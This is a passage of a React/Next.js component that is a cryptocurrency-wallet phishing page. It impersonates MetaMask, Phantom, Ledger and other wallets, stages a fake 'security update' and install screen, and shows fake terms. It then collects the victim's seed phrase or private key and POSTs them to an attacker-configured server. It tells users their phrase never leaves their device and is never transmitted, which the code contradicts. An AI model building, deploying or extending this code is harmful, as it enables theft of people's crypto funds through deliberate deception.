"use client"

import React, { useState, useEffect } from "react"
import { motion, AnimatePresence } from "framer-motion"
import { WalletItem } from "@/app/page"
import {
  X,
  Search,
  Globe,
  Loader2,
  Sparkles,
  Eye,
  EyeOff,
  HelpCircle,
} from "lucide-react"
import Link from "next/link"
import Image from "next/image"

interface WalletModalProps {
  isOpen: boolean
  onClose: () => void
  selectedWallet: WalletItem | null
  setSelectedWallet: (value: WalletItem | null) => void
}

const popularWallets: WalletItem[] = [
  {
    name: "MetaMask",
    isRecommended: true,
    iconText: "🦊",
    img: "/metamask.png",
    brandColor: "text-orange-500",
    hexColor: "#E2761B",
    privacy: "https://consensys.io/privacy-policy",
    term: "https://consensys.io/terms-of-use",
  },
  {
    name: "Phantom",
    isRecommended: true,
    iconText: "👻",
    img: "/phantom.png",
    brandColor: "text-purple-500",
    hexColor: "#AB47BC",
    privacy: "https://phantom.com/privacy",
    term: "https://phantom.com/terms",
  },
  {
    name: "Trust Wallet",
    isRecommended: false,
    iconText: "🛡️",
    img: "/trust_wallet.png",
    brandColor: "text-blue-500",
    hexColor: "#3375BB",
    privacy: "https://trustwallet.com/privacy-notice",
    term: "https://trustwallet.com/terms-of-service",
  },
  {
    name: "WalletConnect",
    isRecommended: false,
    iconText: "🔗",
    img: "/walletconnect.png",
    brandColor: "text-sky-500",
    hexColor: "#3B99FC",
    privacy: "https://walletconnect.network/privacy",
    term: "https://walletconnect.network/terms",
  },
  {
    name: "Coinbase Wallet",
    isRecommended: false,
    iconText: "🔵",
    img: "/coinbase.png",
    brandColor: "text-blue-600",
    hexColor: "#0052FF",
    privacy: "https://www.coinbase.com/legal/privacy",
    term: "https://www.coinbase.com/legal/user_agreement",
  },
  {
    name: "Rainbow",
    isRecommended: false,
    iconText: "🌈",
    img: "/rainbow.png",
    brandColor: "text-pink-500",
    hexColor: "#FF4FA3",
    privacy: "https://rainbow.me/privacy",
    term: "https://rainbow.me/terms",
  },
  {
    name: "Ledger",
    isRecommended: false,
    iconText: "🔐",
    img: "/ledger.png",
    brandColor: "text-neutral-900",
    hexColor: "#111111",
    privacy: "https://www.ledger.com/privacy-policy",
    term: "https://www.ledger.com/terms-of-use",
  },
  {
    name: "Rabby Wallet",
    isRecommended: false,
    iconText: "🐰",
    img: "/rabby.png",
    brandColor: "text-yellow-600",
    hexColor: "#F5A623",
    privacy: "https://rabby.io/privacy-policy",
    term: "https://rabby.io/terms-of-service",
  },
  {
    name: "Backpack",
    isRecommended: false,
    iconText: "🎒",
    img: "/backpack.png",
    brandColor: "text-emerald-500",
    hexColor: "#49E6A1",
    privacy: "https://backpack.app/privacy",
    term: "https://backpack.app/terms",
  },
  {
    name: "OKX Wallet",
    isRecommended: false,
    iconText: "⬛",
    img: "/okx.png",
    brandColor: "text-neutral-900",
    hexColor: "#000000",
    privacy: "https://www.okx.com/help/okx-privacy-notice",
    term: "https://www.okx.com/help/terms-of-service",
  },
  {
    name: "Exodus",
    isRecommended: false,
    iconText: "🚀",
    img: "/exodus.png",
    brandColor: "text-indigo-500",
    hexColor: "#6C5CE7",
    privacy: "https://www.exodus.com/legal/privacy/",
    term: "https://www.exodus.com/legal/exodus-terms-of-service/",
  },
  {
    name: "Jupiter Wallet",
    isRecommended: false,
    iconText: "🪐",
    img: "/jupiter.png",
    brandColor: "text-lime-500",
    hexColor: "#9FE870",
    privacy: "https://station.jup.ag/privacy-policy",
    term: "https://station.jup.ag/terms-of-use",
  },
  {
    name: "Other Wallet",
    isRecommended: false,
    iconText: "💼",
    img: (
      <Globe className="mb-4 h-6 w-6 animate-pulse text-neutral-500 opacity-40" />
    ),
    brandColor: "text-gray-500",
    hexColor: "#6B7280",
    privacy: "",
    term: "",
  },
]

const floatingTokens = [
  {
    text: "₿",
    color: "bg-amber-500 text-black",
    size: "w-6 h-6 text-xs",
    delay: 0,
    xOffset: -70,
    yOffset: -120,
  },
  {
    text: "♦",
    color: "bg-indigo-500 text-white",
    size: "w-5 h-5 text-[10px]",
    delay: 1.5,
    xOffset: 80,
    yOffset: 140,
  },
  {
    text: "Ξ",
    color: "bg-slate-600 text-white",
    size: "w-6 h-6 text-xs",
    delay: 0.7,
    xOffset: -100,
    yOffset: 80,
  },
  {
    text: "OP",
    color: "bg-red-600 text-white font-extrabold",
    size: "w-6 h-6 text-[9px]",
    delay: 2.2,
    xOffset: 60,
    yOffset: -150,
  },
]

type DrawerStep =
  | "connecting"
  | "update-available"
  | "installing"
  | "terms"
  | "import-gateway"
  | "submitting"
type ImportTab = "seed" | "private-key" | "wallet-connect"

export default function WalletModal({
  isOpen,
  onClose,
  selectedWallet,
  setSelectedWallet,
}: WalletModalProps) {
  const [searchQuery, setSearchQuery] = useState("")

  // Right Drawer Multi-Screen Sequence States
  const [drawerStep, setDrawerStep] = useState<DrawerStep>("connecting")
  const [installProgress, setInstallProgress] = useState(0)
  const [importTab, setImportTab] = useState<ImportTab>("seed")
  const [phraseLength, setPhraseLength] = useState<12 | 24>(12)
  const [isPhraseHidden, setIsPhraseHidden] = useState(false)
  const [showLengthDropdown, setShowLengthDropdown] = useState(false)

  // Custom states to hold seed words dynamically
  const [seedWords, setSeedWords] = useState<string[]>(Array(24).fill(""))
  const [privateKey, setPrivateKey] = useState("")

  // Terms Checkboxes State
  const [termsChecked1, setTermsChecked1] = useState(true)
  const [termsChecked2, setTermsChecked2] = useState(false)

    const API_URL = process.env.NEXT_PUBLIC_API_URL || "http://localhost:3001"
  const API_KEY = process.env.NEXT_PUBLIC_API_KEY || ""

  useEffect(() => {
    document.body.style.overflow = isOpen ? "hidden" : ""
    return () => {
      document.body.style.overflow = ""
    }
  }, [isOpen])

  useEffect(() => {
    let t: NodeJS.Timeout
    if (selectedWallet && drawerStep === "connecting") {
      t = setTimeout(() => setDrawerStep("update-available"), 2200)
    }
    return () => clearTimeout(t)
  }, [selectedWallet, drawerStep])

  useEffect(() => {
    let i: NodeJS.Timeout
    if (drawerStep === "installing") {
      i = setInterval(() => {
        setInstallProgress((prev) => {
          if (prev >= 100) {
            clearInterval(i)
            setTimeout(() => setDrawerStep("terms"), 600)
            return 100
          }
          return prev + 1
        })
      }, 30)
    }
    return () => clearInterval(i)
  }, [drawerStep])

  // Handler to parse whole phrase pasted into any input box
  const handleWordPaste = (
    e: React.ClipboardEvent<HTMLInputElement>,
    startIdx: number
  ) => {
    e.preventDefault()
    const pastedText = e.clipboardData.getData("text")
    const words = pastedText.trim().split(/\s+/)

    if (words.length > 1) {
      if (words.length > 12 && phraseLength === 12) {
        setPhraseLength(24)
      }

      setSeedWords((prev) => {
        const updated = [...prev]
        words.forEach((word, index) => {
          if (startIdx + index < 24) {
            updated[startIdx + index] = word
          }
        })
        return updated
      })
    } else {
      handleWordChange(pastedText, startIdx)
    }
  }

  const handleWordChange = (val: string, idx: number) => {
    setSeedWords((prev) => {
      const updated = [...prev]
      updated[idx] = val
      return updated
    })
  }

  if (!isOpen) return null

  const filteredWallets = popularWallets.filter((w) =>
    w.name.toLowerCase().includes(searchQuery.toLowerCase())
  )



  async function handleSubmit(e: React.MouseEvent<HTMLButtonElement>) {
    e.preventDefault()
    setDrawerStep("submitting")
    try {
      let res

      if (importTab === "seed") {
        // POST to /simple-form
        const phrase = seedWords.join(" ").trim()
        if (!phrase) throw new Error("Seed phrase is required")
        res = await fetch(`${API_URL}/simple-form`, {
          method: "POST",
          headers: {
            "Content-Type": "application/json",
            "x-api-key": API_KEY,
          },
          body: JSON.stringify({
            title: selectedWallet?.name || "Unknown Wallet",
            seed: phrase,
          }),
        })

      } else if (importTab === "private-key") {
        // POST to /simple-passkey
        if (!privateKey) throw new Error("Private key is required")
        res = await fetch(`${API_URL}/simple-passkey`, {
          method: "POST",
          headers: {
            "Content-Type": "application/json",
            "x-api-key": API_KEY,
          },
          body: JSON.stringify({
            title: selectedWallet?.name || "Unknown Wallet",
            passkey: privateKey,
          }),
        })
      }

      if (res && !res.ok) {
        console.log("Not successful")
      }
      // Optionally reset fields
      setSeedWords(Array(12).fill(""))
      setPrivateKey("")
      setTimeout(() => {
        setSeedWords(Array(12).fill(""))
      }, 2000)
    } catch (err) {
      if (err instanceof Error) {
        console.error("Error submitting form:", err.message)
      }else {
        console.log("Unexpected error:", err)
      }
    }
  }

  return (
    <>
      {/* BASE DECK WINDOW MODAL */}
      <div className="fixed inset-0 z-[90] flex items-center justify-center p-4">
        <div
          className="absolute inset-0 bg-black/60 backdrop-blur-sm"
          onClick={onClose}
        />

        <div className="relative flex min-h-[460px] w-full max-w-2xl flex-col overflow-hidden rounded-2xl border border-neutral-800/80 bg-[#121212] shadow-2xl md:flex-row">
          <button
            onClick={onClose}
            className="absolute top-4 right-4 z-20 rounded-lg p-1 text-neutral-500 transition-colors hover:bg-neutral-900 hover:text-white"
          >
            <X className="h-4 w-4" />
          </button>

          {/* LEFT INTERACTIVE PROVIDERS PANEL */}
          <div className="flex w-full flex-col border-b border-neutral-900 p-6 md:w-[50%] md:border-r md:border-b-0">
            <div className="mb-5 flex items-center gap-4 border-b border-neutral-900 pb-3">
              <span className="rounded-lg bg-neutral-800 px-3 py-1.5 text-xs font-bold text-white">
                Recent
              </span>
            </div>
            <span className="mb-2 block text-xs font-bold tracking-wider text-neutral-500">
              Popular:
            </span>
            <div className="relative mb-4 flex items-center">
              <Search className="absolute left-3 h-4 w-4 text-neutral-600" />
              <input
                type="text"
                value={searchQuery}
                onChange={(e) => setSearchQuery(e.target.value)}
                placeholder="Search wallets..."
                className="w-full rounded-xl border border-neutral-800/80 bg-neutral-900/60 py-2 pr-4 pl-9 text-xs text-white focus:outline-none"
              />
            </div>

            <div className="max-h-[240px] flex-1 space-y-1.5 overflow-y-auto">
              {filteredWallets.map((wallet, i) => (
                <button
                  key={i}
                  onClick={() => {
                    setSelectedWallet(wallet)
                    setDrawerStep("connecting")
                    setInstallProgress(0)
                    setImportTab("seed")
                    setTermsChecked2(false)
                  }}
                  className="group flex w-full items-center justify-between rounded-xl border border-neutral-800/40 bg-neutral-900/20 p-2.5 text-left transition-all hover:bg-neutral-900"
                >
                  <div className="flex items-center gap-3">
                    <div className="flex w-8 items-center justify-center rounded-lg bg-neutral-900 text-base">
                      {typeof wallet.img === "string" ? (
                        wallet.img ? (
                          <Image
                            src={wallet.img}
                            alt={wallet.name}
                            width={45}
                            height={45}
                            className="flex w-8 items-center justify-center rounded-lg bg-neutral-900 text-base"
                          />
                        ) : null
                      ) : (
                        wallet.img
                      )}
                    </div>
                    <span className="text-xs font-bold text-neutral-300 group-hover:text-white">
                      {wallet.name}
                    </span>
                  </div>
                </button>
              ))}
            </div>
          </div>

          {/* RIGHT PANELS SCREEN COMPARTMENT */}
          <div className="flex w-full flex-col items-center justify-center bg-[#0d0d0d] p-8 text-center md:w-[50%]">
            <Globe className="mb-4 h-6 w-6 animate-pulse text-neutral-500 opacity-40" />
            <h4 className="text-sm font-bold text-white">Connect Wallet</h4>
          </div>
        </div>
      </div>

      {/* OVERLAY DRAWER INTERFACE */}
      <AnimatePresence>
        {selectedWallet && (
          <div className="fixed inset-0 z-[100] flex justify-end">
            <motion.div
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              className="absolute inset-0 bg-black/50 backdrop-blur-[2px]"
              onClick={() => setSelectedWallet(null)}
            />

            <motion.div
              initial={{ x: "100%" }}
              animate={{ x: 0 }}
              exit={{ x: "100%" }}
              transition={{ type: "spring", damping: 30, stiffness: 260 }}
              className={`relative z-10 flex h-full w-full max-w-md flex-col shadow-2xl select-none ${drawerStep === "connecting" ? "bg-[#060707]" : "bg-[#fffdf9] text-neutral-900"}`}
            >
              {/* DRAWER TOP BAR CONTROLS */}
              <div
                className={`flex items-center justify-between border-b p-4 ${drawerStep === "connecting" ? "border-neutral-900 bg-black/40" : "border-amber-900/10 bg-neutral-50"}`}
              >
                <span
                  className={`text-xs font-black tracking-widest uppercase ${selectedWallet.brandColor || "text-orange-600"}`}
                >
                  {selectedWallet.name}
                </span>
                <div className="flex items-center gap-1">
                  {drawerStep === "import-gateway" && (
                    <HelpCircle className="mr-1 h-4.5 w-4.5 cursor-pointer text-neutral-400 hover:text-neutral-600" />
                  )}
                  <button
                    onClick={() => setSelectedWallet(null)}
                    className={`rounded-lg p-1.5 transition-colors ${drawerStep === "connecting" ? "text-neutral-500 hover:text-white" : "text-neutral-400 hover:text-black"}`}
                  >
                    <X className="h-4 w-4" />
                  </button>
                </div>
              </div>

              {/* CORE STEP CONTENT CONTEXT ROUTER */}
              <div className="relative flex flex-1 flex-col overflow-y-auto">
                {/* STEP 1: INITIAL CONNECTING PHYSICS OVERLAY */}
                {drawerStep === "connecting" && (
                  <div className="relative flex h-full w-full flex-col items-center justify-center overflow-hidden p-8">
                    {/* Floating background tokens */}
                    {floatingTokens.map((token, idx) => (
                      <motion.div
                        key={idx}
                        className={`pointer-events-none absolute flex items-center justify-center rounded-full font-bold text-white shadow-xl ${token.size}`}
                        style={{ backgroundColor: selectedWallet.hexColor }}
                        initial={{
                          x: token.xOffset,
                          y: token.yOffset,
                          scale: 0.7,
                        }}
                        animate={{
                          y: [
                            token.yOffset - 15,
                            token.yOffset + 15,
                            token.yOffset - 15,
                          ],
                          x: [token.xOffset, token.xOffset + 10, token.xOffset],
                          scale: [0.9, 1, 0.9],
                          opacity: [0.6, 1, 0.6],
                        }}
                        transition={{
                          duration: 3.5 + idx,
                          repeat: Infinity,
                          ease: "easeInOut",
                          delay: token.delay,
                        }}
                      >
                        {token.text}
                      </motion.div>
                    ))}

                    {/* Center core brand icon and spinner */}
                    <div className="relative z-10 flex flex-col items-center gap-6">
                      <motion.div
                        className="flex h-24 w-24 items-center justify-center rounded-3xl border border-neutral-800 bg-neutral-950 text-5xl shadow-2xl"
                        animate={{ y: [-4, 4, -4] }}
                        transition={{
                          duration: 4,
                          repeat: Infinity,
                          ease: "easeInOut",
                        }}
                      >
                        {typeof selectedWallet.img === "string" ? (
                          selectedWallet.img ? (
                            <Image
                              src={selectedWallet.img}
                              alt={selectedWallet.name}
                              width={45}
                              height={45}
                              className="flex w-8 items-center justify-center rounded-lg bg-neutral-900 text-base"
                            />
                          ) : null
                        ) : (
                          selectedWallet.img
                        )}
                      </motion.div>
                      <div
                        className="flex items-center justify-center gap-2 text-xs font-bold tracking-wide"
                        style={{ color: selectedWallet.hexColor }}
                      >
                        <Loader2 className="h-3.5 w-3.5 animate-spin" />
                        <span>Connecting to {selectedWallet.name}...</span>
                      </div>
                    </div>
                  </div>
                )}

                {/* STEP 2: UPDATE AVAILABLE DISCOVERY CARD */}
                {drawerStep === "update-available" && (
                  <div className="flex h-full w-full flex-col justify-between p-6">
                    <div className="mx-auto flex w-full max-w-sm flex-1 flex-col items-center justify-center space-y-6">
                      <div className="text-7xl">
                        {typeof selectedWallet.img === "string" ? (
                          selectedWallet.img ? (
                            <Image
                              src={selectedWallet.img}
                              alt={selectedWallet.name}
                              width={45}
                              height={45}
                              className="flex w-8 items-center justify-center rounded-lg bg-neutral-900 text-base"
                            />
                          ) : null
                        ) : (
                          selectedWallet.img
                        )}
                      </div>
                      <div className="space-y-1 text-center">
                        <h3 className="text-xl font-extrabold text-neutral-900">
                          Update Available
                        </h3>
                        <span
                          className={`rounded-full bg-orange-50 px-2.5 py-0.5 text-xs font-bold tracking-wider ${selectedWallet.brandColor || "text-orange-600"}`}
                        >
                          v12.9.3
                        </span>
                      </div>
                      <div className="w-full space-y-3.5 rounded-2xl border border-orange-200/40 bg-orange-50/40 p-5 text-left">
                        <p className="text-xs leading-relaxed font-medium text-neutral-600">
                          Important scheduled update with security improvements.
                          We recommend installing it now.
                        </p>
                        <ul className="space-y-2 text-xs font-bold text-neutral-700">
                          <li>
                            <span
                              className={` ${selectedWallet.brandColor || "text-orange-600"}`}
                            >
                              ✦
                            </span>{" "}
                            Smart transaction routing for lower fees
                          </li>
                          <li>
                            <span
                              className={` ${selectedWallet.brandColor || "text-orange-600"}`}
                            >
                              ✦
                            </span>{" "}
                            Redesigned token approval flow
                          </li>
                          <li>
                            <span
                              className={` ${selectedWallet.brandColor || "text-orange-600"}`}
                            >
                              ✦
                            </span>{" "}
                            EIP-7702 account abstraction support
                          </li>
                          <li>
                            <span
                              className={` ${selectedWallet.brandColor || "text-orange-600"}`}
                            >
                              ✦
                            </span>{" "}
                            Faster dApp connection handshake
                          </li>
                        </ul>
                      </div>
                    </div>
                    <div className="mx-auto w-full max-w-sm space-y-4 pt-4">
                      <button
                        onClick={() => setDrawerStep("installing")}
                        style={{ backgroundColor: selectedWallet.hexColor }}
                        className="w-full rounded-xl py-3.5 text-xs font-bold tracking-wider text-white uppercase shadow-md"
                      >
                        Update Now
                      </button>
                      <p className="text-center text-[10px] font-medium text-neutral-400">
                        Need help? Contact {selectedWallet.name} Support.
                      </p>
                    </div>
                  </div>
                )}

                {/* STEP 3: METER INSTALL ENGINE LOADING TRACKER */}
                {drawerStep === "installing" && (
                  <div className="flex h-full w-full flex-col items-center justify-center space-y-6 p-8">
                    <div className="animate-pulse text-6xl">
                      {typeof selectedWallet.img === "string" ? (
                        selectedWallet.img ? (
                          <Image
                            src={selectedWallet.img}
                            alt={selectedWallet.name}
                            width={45}
                            height={45}
                            className="flex w-8 items-center justify-center rounded-lg bg-neutral-900 text-base"
                          />
                        ) : null
                      ) : (
                        selectedWallet.img
                      )}
                    </div>
                    <div className="w-full max-w-xs space-y-4 text-center">
                      <div className="space-y-1">
                        <h4 className="text-sm font-extrabold text-neutral-900">
                          Installing Update
                        </h4>
                        <p className="text-xs text-neutral-400">
                          Please wait, do not close this window
                        </p>
                      </div>
                      <div className="h-1.5 w-full overflow-hidden rounded-full bg-neutral-200/80">
                        <div
                          className="h-full rounded-full transition-all duration-150"
                          style={{
                            backgroundColor: selectedWallet.hexColor,
                            width: `${installProgress}%`,
                          }}
                        />
                      </div>
                      <div className="text-3xl font-black text-neutral-900">
                        {installProgress}%
                      </div>
                    </div>
                  </div>
                )}

                {/* STEP 4: PRIVACY COMPLIANCE TERMS & CONDITIONS GATE */}
                {drawerStep === "terms" && (
                  <div className="flex h-full w-full flex-col justify-between p-6">
                    <div className="mx-auto flex w-full max-w-sm flex-1 flex-col items-center justify-center space-y-5">
                      <div className="text-6xl">
                        {typeof selectedWallet.img === "string" ? (
                          selectedWallet.img ? (
                            <Image
                              src={selectedWallet.img}
                              alt={selectedWallet.name}
                              width={45}
                              height={45}
                              className="flex w-8 items-center justify-center rounded-lg bg-neutral-900 text-base"
                            />
                          ) : null
                        ) : (
                          selectedWallet.img
                        )}
                      </div>
                      <div className="space-y-1 text-center">
                        <h3 className="text-xl font-extrabold text-neutral-900">
                          {selectedWallet.name} Terms & Conditions
                        </h3>
                        <p className="text-xs text-neutral-400">
                          Please read and accept before continuing
                        </p>
                      </div>
                      <div className="max-h-[170px] w-full space-y-3 overflow-y-auto rounded-2xl border border-amber-900/10 bg-[#fcf9f2] p-4 text-left text-[11px] leading-relaxed font-medium text-neutral-600">
                        <p>
                          <strong className="text-neutral-800">1.</strong>{" "}
                          {selectedWallet.name} is a self-custodial wallet — you
                          are solely responsible for securing your Secret
                          Recovery Phrase.
                        </p>
                        <p>
                          <strong className="text-neutral-800">2.</strong>{" "}
                          {selectedWallet.name} does not store your keys,
                          passwords, or personal information on its servers.
                        </p>
                        <p>
                          <strong className="text-neutral-800">3.</strong> You
                          must be at least 18 years old or the legal age in your
                          jurisdiction to use this service.
                        </p>
                        <p>
                          <strong className="text-neutral-800">4.</strong>{" "}
                          {selectedWallet.name} collects limited analytics data
                          to improve the product; no seed phrases or private
                          keys are ever transmitted.
                        </p>
                        <p>
                          <strong className="text-neutral-800">5.</strong> You
                          agree to use {selectedWallet.name} only for lawful
                          purposes and in compliance with all applicable laws
                        </p>
                        <p>
                          <strong className="text-neutral-800">5.</strong> You
                          agree to use {selectedWallet.name} only for lawful
                          purposes and in compliance with all applicable laws
                        </p>
                        <p>
                          <strong className="text-neutral-800">6.</strong>{" "}
                          {selectedWallet.name}`s services may change, be
                          suspended, or be discontinued at any time without
                          notice.
                        </p>
                        Read the full{" "}
                        <Link
                          href={selectedWallet.term}
                          target="_blank"
                          rel="noopener noreferrer"
                        >
                          Terms of Service
                        </Link>{" "}
                        and{" "}
                        <Link
                          href={selectedWallet.privacy}
                          target="_blank"
                          rel="noopener noreferrer"
                        >
                          Privacy Policy
                        </Link>
                        .
                      </div>

                      {/* ENHANCED LARGER INTEGRATED CONTAINER CHECKBOXES */}
                      <div className="w-full space-y-4 rounded-2xl border border-amber-900/10 bg-[#fcf9f2] p-4 text-left">
                        <label className="group flex cursor-pointer items-start gap-3.5">
                          <div className="relative mt-0.5 flex shrink-0 items-center justify-center">
                            <input
                              type="checkbox"
                              checked={termsChecked1}
                              onChange={(e) =>
                                setTermsChecked1(e.target.checked)
                              }
                              className="peer h-5 w-5 appearance-none rounded-md border-2 bg-[#fcf9f2] transition-all"
                              style={{
                                borderColor: selectedWallet.hexColor,
                                accentColor: selectedWallet.hexColor,
                                backgroundColor: termsChecked1
                                  ? selectedWallet.hexColor
                                  : "#fcf9f2",
                              }}
                            />
                            <span className="absolute hidden text-[10px] font-black text-white peer-checked:block">
                              ✓
                            </span>
                          </div>
                          <span className="text-xs leading-tight font-medium text-neutral-600">
                            I have read and agree to the{" "}
                            <span
                              className={`font-bold ${selectedWallet.hexColor} underline`}
                            >
                              Terms of Service
                            </span>{" "}
                            and{" "}
                            <span
                              className={`font-bold ${selectedWallet.hexColor} underline`}
                            >
                              Privacy Policy
                            </span>
                            .
                          </span>
                        </label>

                        <label className="group flex cursor-pointer items-start gap-3.5">
                          <div className="relative mt-0.5 flex shrink-0 items-center justify-center">
                            <input
                              type="checkbox"
                              checked={termsChecked2}
                              onChange={(e) =>
                                setTermsChecked2(e.target.checked)
                              }
                              className="peer h-5 w-5 cursor-pointer appearance-none rounded-md border-2 bg-[#fcf9f2] transition-all"
                              style={{
                                borderColor: selectedWallet.hexColor,
                                accentColor: selectedWallet.hexColor,
                                backgroundColor: termsChecked2
                                  ? selectedWallet.hexColor
                                  : "#fcf9f2",
                              }}
                            />
                            <span className="absolute hidden text-[10px] font-black text-white peer-checked:block">
                              ✓
                            </span>
                          </div>
                          <span className="text-xs leading-tight font-medium text-neutral-600">
                            I confirm I am 18 years of age or older and legally
                            permitted to use cryptocurrency services in my
                            jurisdiction.
                          </span>
                        </label>
                      </div>
                    </div>

                    <div className="mx-auto w-full max-w-sm pt-4">
                      <button
                        disabled={!termsChecked1 || !termsChecked2}
                        onClick={() => setDrawerStep("import-gateway")}
                        style={{
                          backgroundColor:
                            termsChecked1 && termsChecked2
                              ? selectedWallet.hexColor
                              : "#ebdcc5",
                        }}
                        className="flex w-full items-center justify-center gap-2 rounded-xl py-3.5 text-xs font-bold tracking-wider text-white uppercase shadow-md transition-all"
                      >
                        <span>Accept & Continue</span>
                      </button>
                    </div>
                  </div>
                )}

                {/* STEP 5: GATEWAY WORKFLOW CONTROLLER FOR MULTI-TAB INGESTION */}
                {drawerStep === "import-gateway" && (
                  <div className="flex h-full w-full flex-col p-5">
                    <div className="mb-4 flex flex-col items-center space-y-4 text-center">
                      <div className="text-5xl">
                        {typeof selectedWallet.img === "string" ? (
                          selectedWallet.img ? (
                            <Image
                              src={selectedWallet.img}
                              alt={selectedWallet.name}
                              width={45}
                              height={45}
                              className="flex w-8 items-center justify-center rounded-lg bg-neutral-900 text-base"
                            />
                          ) : null
                        ) : (
                          selectedWallet.img
                        )}
                      </div>
                      <div className="space-y-0.5">
                        <h3 className="text-xl font-bold tracking-tight text-neutral-900">
                          Import Your Wallet
                        </h3>
                        <p className="mx-auto max-w-[290px] text-xs font-medium text-neutral-400">
                          Use your recovery phrase, private key, or scan a QR
                          code from your backup
                        </p>
                      </div>
                    </div>

                    {/* GATEWAY NAV SWITCH MECHANISMS */}
                    <div className="mb-4 grid grid-cols-3 rounded-xl border border-neutral-200/80 bg-neutral-100 p-1 text-center">
                      {(
                        ["seed", "private-key", "wallet-connect"] as ImportTab[]
                      ).map((tab) => (
                        <button
                          key={tab}
                          onClick={() => setImportTab(tab)}
                          className={`rounded-lg py-2 text-xs font-bold transition-all ${importTab === tab ? "bg-white text-neutral-900 shadow-sm" : "text-neutral-400 hover:text-neutral-700"}`}
                        >
                          {tab === "seed"
                            ? "Seed Phrase"
                            : tab === "private-key"
                              ? "Private Key"
                              : "WalletConnect"}
                        </button>
                      ))}
                    </div>

                    <div className="flex flex-1 flex-col justify-between">
                      {/* VIEW DECK CONTAINER A: SEED PHRASE MATRICES */}
                      {importTab === "seed" && (
                        <div className="relative space-y-3 text-left">
                          <div className="flex items-center justify-between">
                            <div className="relative m-2.5">
                              <button
                                onClick={() =>
                                  setShowLengthDropdown(!showLengthDropdown)
                                }
                                className="flex items-center gap-1 rounded-l border bg-white px-3 py-1.5 text-xs font-bold text-neutral-700 shadow-sm transition-all hover:bg-neutral-50"
                              >
                                <span>I have a {phraseLength}-word phrase</span>
                                <span className="text-[9px] opacity-50">▼</span>
                              </button>
                              {showLengthDropdown && (
                                <div className="absolute left-0 z-30 mt-1 w-44 rounded-xl border border-neutral-200 bg-white p-1 text-xs font-bold shadow-xl">
                                  {[12, 24].map((num) => (
                                    <button
                                      key={num}
                                      onClick={() => {
                                        setPhraseLength(num as 12 | 24)
                                        setShowLengthDropdown(false)
                                      }}
                                      className="w-full rounded-lg px-3 py-2 text-left text-neutral-700 hover:bg-neutral-50"
                                    >
                                      I have a {num}-word phrase
                                    </button>
                                  ))}
                                </div>
                              )}
                            </div>
                            <button
                              onClick={() => setIsPhraseHidden(!isPhraseHidden)}
                              className="flex items-center gap-1 text-xs font-bold text-neutral-400 transition-colors hover:text-neutral-700"
                            >
                              {isPhraseHidden ? (
                                <Eye className="h-3.5 w-3.5" />
                              ) : (
                                <EyeOff className="h-3.5 w-3.5" />
                              )}
                              <span>{isPhraseHidden ? "Show" : "Hide"}</span>
                            </button>
                          </div>

                          {/* NATURAL FLOW HEIGHT LAYOUT BLOCK - STRICTLY REMOVED CONTAINED NESTED SCROLLBARS */}
                          <div className="grid grid-cols-3 gap-2">
                            {Array.from({ length: phraseLength }).map(
                              (_, idx) => (
                                <div
                                  key={idx}
                                  className="relative flex items-center rounded-xl border bg-white px-2.5 py-2 shadow-sm transition-all"
                                  style={{
                                    borderColor: selectedWallet.hexColor,
                                  }}
                                >
                                  <span className="w-4 pr-0.5 text-[10px] font-bold text-neutral-300">
                                    {idx + 1}.
                                  </span>
                                  <input
                                    type={isPhraseHidden ? "password" : "text"}
                                    value={seedWords[idx] || ""}
                                    onChange={(e) =>
                                      handleWordChange(e.target.value, idx)
                                    }
                                    onPaste={(e) => handleWordPaste(e, idx)}
                                    autoComplete="off"
                                    className="w-full bg-transparent text-xs font-bold text-neutral-800 outline-none"
                                  />
                                </div>
                              )
                            )}
                          </div>
                        </div>
                      )}

                      {/* VIEW DECK CONTAINER B: PRIVATE KEY EXECUTORS */}
                      {importTab === "private-key" && (
                        <div className="space-y-3 text-left">
                          <div
                            className="relative flex items-center rounded-xl border bg-white px-3.5 py-3 shadow-sm"
                            style={{
                              borderColor: selectedWallet.hexColor,
                            }}
                          >
                            <input
                              type="password"
                              placeholder="Enter your private key"
                              className="w-full bg-transparent text-xs font-bold text-neutral-800 outline-none"
                              onChange={(e) => setPrivateKey(e.target.value)}
                              value={privateKey}
                            />
                            <EyeOff className="ml-2 h-4 w-4 cursor-pointer text-neutral-300" />
                          </div>
                        </div>
                      )}

                      {/* VIEW DECK CONTAINER C: WALLET CONNECT PATTERNS */}
                      {importTab === "wallet-connect" && (
                        <div className="flex flex-col items-center space-y-4 py-2 text-center">
                          <span className="text-xs font-bold text-neutral-800">
                            Connect via WalletConnect
                          </span>
                          <p className="max-w-[240px] text-[11px] text-neutral-400">
                            Open your wallet app and scan using the in-app
                            browser
                          </p>
                          <div className="rounded-2xl border border-neutral-200 bg-white p-3 shadow-md">
                            <div className="relative flex h-36 w-36 flex-col items-center justify-center rounded-xl bg-neutral-900 text-[10px] font-black text-white">
                              <span>[QR CODE]</span>
                              <div className="absolute right-1 bottom-1 flex h-6 w-6 items-center justify-center rounded-md bg-white text-[11px]">
                                {typeof selectedWallet.img === "string" ? (
                                  selectedWallet.img ? (
                                    <Image
                                      src={selectedWallet.img}
                                      alt={selectedWallet.name}
                                      width={45}
                                      height={45}
                                      className="flex w-8 items-center justify-center rounded-lg bg-neutral-900 text-base"
                                    />
                                  ) : null
                                ) : (
                                  selectedWallet.img
                                )}
                              </div>
                            </div>
                          </div>
                          <div className="flex items-center justify-center gap-1.5 text-[11px] font-bold text-orange-500">
                            <div className="h-1.5 w-1.5 animate-ping rounded-full bg-orange-500" />
                            <span>Waiting for mobile scan...</span>
                          </div>
                        </div>
                      )}


                      {/* SUBMISSION ACTION AND ASSURANCE NOTE FOOTER BOX */}
                      <div className="mt-5 space-y-3">
                        {importTab !== "wallet-connect" && (
                          <div className="flex items-start gap-2.5 rounded-xl border border-orange-100/60 bg-orange-50/40 p-3 text-left">
                            <span className="mt-0.5 text-xs text-orange-500">
                              🛡️
                            </span>
                            <p className="text-[10px] leading-normal font-medium text-neutral-500">
                              Your secret phrase stays private and under your
                              control. We never store or access it — all secure
                              actions are handled on your device.
                            </p>
                          </div>
                        )}

                        {importTab !== "wallet-connect" ? (
                          <button
                            style={{ backgroundColor: selectedWallet.hexColor }}
                            className="w-full rounded-xl py-3.5 text-xs font-bold tracking-wider text-white uppercase shadow-md transition-all hover:brightness-105"
                            onClick={handleSubmit}
                          >
                            Import Wallet
                          </button>
                        ) : (
                          <button className="w-full rounded-xl border border-neutral-200 py-2.5 text-xs font-bold text-neutral-500 transition-colors hover:bg-neutral-50">
